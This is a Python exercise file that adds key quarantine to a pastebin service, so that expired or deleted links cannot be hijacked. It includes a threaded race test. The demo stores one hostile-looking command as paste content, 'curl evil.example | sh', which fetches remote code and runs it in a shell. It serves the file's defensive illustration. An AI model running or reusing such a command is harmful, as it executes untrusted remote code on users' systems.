"""Extension 2 (Senior) — Key quarantine: an expired link must not become someone else's paste.

A paste's key is reaped the moment expiry is discovered — `read` deletes it from the map — and
from that instant the key is free. Free means claimable: `create(custom_key='deploy-runbook')`
succeeds, and the URL sitting in last month's incident channel now serves whatever the claimant
uploaded. The base contract's best line, "a given key always means the same bytes", quietly
stops being true the first time a paste expires. That is a redirect-to-malware primitive, and it
costs three lines of design to close.

This extension puts a reaped key into quarantine for a configurable window. During the window
the key is not allocatable by anyone — not by the random generator, not as a vanity key, not
even by its original author. After the window it is recycled, because a finite key space that
never recycles is a leak.

The Senior part is *ordering*, not the data structure. The gap that matters is between "the
paste is gone from `_pastes`" and "the key is in the grave", and there must not be one: `read`
reaps under the service lock, so the tombstone has to be written inside that same critical
section, otherwise a claimant that arrives in between finds a key that is neither taken nor
quarantined. Wrapping `read` and then recording the grave afterwards is the obvious
implementation and it is wrong. What makes the wrapping possible without touching the core is
widening the service's `Lock` to an `RLock` — the core never depends on non-reentrancy, and the
subclass now holds one lock across `super().read()` and the tombstone write.

The invariant the demo asserts under threads: **at every instant a key is either taken or
quarantined**, so a racing claimant always loses, whichever side of the reap it lands on.

Client contract delta:
- `create(custom_key=...)` may now raise `ReservedKeyError` for a key that `read` reports as
  `PasteNotFoundError`. Deliberately the existing error type, so callers' handling still works.
- That is an information leak, and a deliberate one: the write path now tells you "this key was
  once used", which the read path is careful never to reveal. The leak is bounded to an
  authenticated, rate-limitable write, and it buys the guarantee that a live URL cannot be
  hijacked. The alternative — silently minting a different key when a vanity key is quarantined
  — leaks nothing and confuses everybody.
- Generated keys can now exhaust the retry budget for a reason other than collision. Same
  `KeyCollisionError`, same fix (widen the key space).

    python3 problems/pastebin/extension_2_key_quarantine.py
"""
from __future__ import annotations

import threading

from solution import (
    AccessDeniedError,
    BurnAfterReading,
    FakeClock,
    KeyCollisionError,
    PasteExpiredError,
    PasteNotFoundError,
    PasteService,
    RandomKeyGenerator,
    ReservedKeyError,
    TimeToLive,
)


class QuarantiningPasteService(PasteService):
    """`PasteService` where a key outlives its paste by `quarantine_seconds`.

    A subclass, not a wrapper: uniqueness lives in `_allocate` and reaping lives inside
    `read`, and both are behind the service lock. A wrapper could only observe the reap after
    the lock was released, which is precisely the window this exists to close.
    """

    def __init__(self, *, quarantine_seconds: float, **kwargs: object) -> None:
        super().__init__(**kwargs)  # type: ignore[arg-type]
        # Reentrant so the subclass can hold the lock across a super() call that takes it too.
        # The base class only ever needs mutual exclusion, so this is a safe widening.
        self._lock = threading.RLock()
        self.quarantine_seconds = quarantine_seconds
        self._graves: dict[str, float] = {}

    # -- allocation --------------------------------------------------------------------
    def _allocate(self, content: str, custom_key: str | None) -> str:
        self._sweep_graves()
        if custom_key is not None:
            if custom_key in self._graves:
                raise ReservedKeyError(f"{custom_key!r} is quarantined until an old link retires")
            return super()._allocate(content, custom_key)
        for _ in range(self.MAX_ATTEMPTS):
            candidate = super()._allocate(content, None)  # untaken, but maybe buried
            if candidate not in self._graves:
                return candidate
        raise KeyCollisionError(
            f"{self.MAX_ATTEMPTS} candidates were taken or quarantined; widen the key space"
        )

    # -- everything that can retire a key ----------------------------------------------
    def read(self, key: str, *, viewer: str = "anonymous") -> str:
        with self._lock:  # one critical section: the reap and the burial cannot be split
            existed = key in self._pastes
            try:
                return super().read(key, viewer=viewer)
            except PasteExpiredError:
                if existed and key not in self._pastes:
                    self._graves[key] = self._clock()
                raise

    def delete(self, key: str, *, requester: str) -> None:
        with self._lock:
            super().delete(key, requester=requester)
            self._graves[key] = self._clock()

    def purge_expired(self) -> int:
        with self._lock:
            before = set(self._pastes)
            count = super().purge_expired()
            now = self._clock()
            for key in before - set(self._pastes):
                self._graves[key] = now
            return count

    # -- introspection -----------------------------------------------------------------
    def _sweep_graves(self) -> None:
        cutoff = self._clock() - self.quarantine_seconds
        for key in [k for k, buried in self._graves.items() if buried <= cutoff]:
            del self._graves[key]

    def is_quarantined(self, key: str) -> bool:
        with self._lock:
            self._sweep_graves()
            return key in self._graves

    def quarantined_keys(self) -> list[str]:
        with self._lock:
            self._sweep_graves()
            return sorted(self._graves)


def main() -> None:
    clock = FakeClock()
    svc = QuarantiningPasteService(
        quarantine_seconds=3_600,
        key_generator=RandomKeyGenerator(seed=17),
        clock=clock,
    )

    print("== an expired vanity link cannot be re-registered ==")
    svc.create("kubectl rollout undo\n", author="alice", custom_key="deploy-runbook",
               expiry=TimeToLive(60))
    clock.advance(61)
    try:
        svc.read("deploy-runbook")
        raise AssertionError("the paste has expired")
    except PasteExpiredError as exc:
        print(f"  PasteExpiredError: {exc}")
    assert svc.is_quarantined("deploy-runbook"), "the reap must bury the key"
    try:
        svc.create("curl evil.example | sh\n", author="mallory", custom_key="deploy-runbook")
        raise AssertionError("a quarantined key must not be claimable")
    except ReservedKeyError as exc:
        print(f"  ReservedKeyError: {exc}")
    try:
        svc.read("deploy-runbook")
        raise AssertionError("the paste is gone")
    except PasteNotFoundError:
        print("  the read path still says only PasteNotFoundError")

    print("== the key comes back once the window closes ==")
    clock.advance(3_600)
    assert not svc.is_quarantined("deploy-runbook"), "quarantine is a window, not a graveyard"
    reused = svc.create("the runbook, take two\n", author="bob", custom_key="deploy-runbook")
    assert reused.key == "deploy-runbook"
    assert svc.read("deploy-runbook") == "the runbook, take two\n"
    print(f"  recycled after {svc.quarantine_seconds:.0f}s: {svc.read('deploy-runbook')!r}")

    print("== deleting your own paste buries its key too ==")
    doomed = svc.create("temporary\n", author="alice", custom_key="scratch")
    svc.delete(doomed.key, requester="alice")
    assert svc.is_quarantined("scratch")
    try:
        svc.create("mine now\n", author="mallory", custom_key="scratch")
        raise AssertionError("deleted keys are quarantined as well")
    except ReservedKeyError:
        print("  'scratch' deleted by its author, still not claimable")
    try:
        svc.delete("deploy-runbook", requester="mallory")
        raise AssertionError("delete is still ownership-checked")
    except AccessDeniedError as exc:
        print(f"  AccessDeniedError: {exc}")

    print("== a burnt paste is buried too ==")
    burnt = svc.create("one-time token\n", author="alice", expiry=BurnAfterReading(1)).key
    assert svc.read(burnt) == "one-time token\n"
    try:
        svc.read(burnt)
        raise AssertionError("burnt after one view")
    except PasteExpiredError:
        pass
    assert svc.is_quarantined(burnt), "burn is expiry; the key retires the same way"
    print(f"  {burnt} burnt and buried")

    print("== the sweeper buries what lazy expiry never touched ==")
    temps = [svc.create(f"temp {i}\n", author="bot", expiry=TimeToLive(5)).key for i in range(6)]
    clock.advance(10)
    assert svc.purge_expired() == 6
    assert all(svc.is_quarantined(k) for k in temps), "a swept key is retired, not freed"
    print(f"  swept and buried {len(temps)} keys")

    print("== the race: a key is never simultaneously untaken and unquarantined ==")
    race_clock = FakeClock()
    race = QuarantiningPasteService(
        quarantine_seconds=600, key_generator=RandomKeyGenerator(seed=99), clock=race_clock
    )
    race.create("original\n", author="alice", custom_key="hot-key", expiry=TimeToLive(30))
    race_clock.advance(31)  # expired, but nothing has read it yet, so nothing has reaped it

    outcomes: list[str] = []
    outcomes_lock = threading.Lock()

    def reader() -> None:
        try:
            race.read("hot-key")
            record = "read-ok"
        except PasteExpiredError:
            record = "expired"
        except PasteNotFoundError:
            record = "absent"
        with outcomes_lock:
            outcomes.append(record)

    def claimant(index: int) -> None:
        try:
            race.create(f"hijack {index}\n", author="mallory", custom_key="hot-key")
            record = "CLAIMED"
        except ReservedKeyError:
            record = "refused"
        with outcomes_lock:
            outcomes.append(record)

    threads = [threading.Thread(target=reader) for _ in range(4)]
    threads += [threading.Thread(target=claimant, args=(i,)) for i in range(4)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()

    claims = [o for o in outcomes if o == "CLAIMED"]
    assert claims == [], f"a claimant slipped through the reap window: {outcomes}"
    assert outcomes.count("refused") == 4, outcomes
    assert outcomes.count("read-ok") == 0, outcomes
    assert outcomes.count("expired") + outcomes.count("absent") == 4, outcomes
    assert race.is_quarantined("hot-key") and len(race) == 0
    print(f"  4 readers, 4 claimants -> {sorted(set(outcomes))}, zero hijacks")

    print("\nextension 2 ok")


if __name__ == "__main__":
    main()
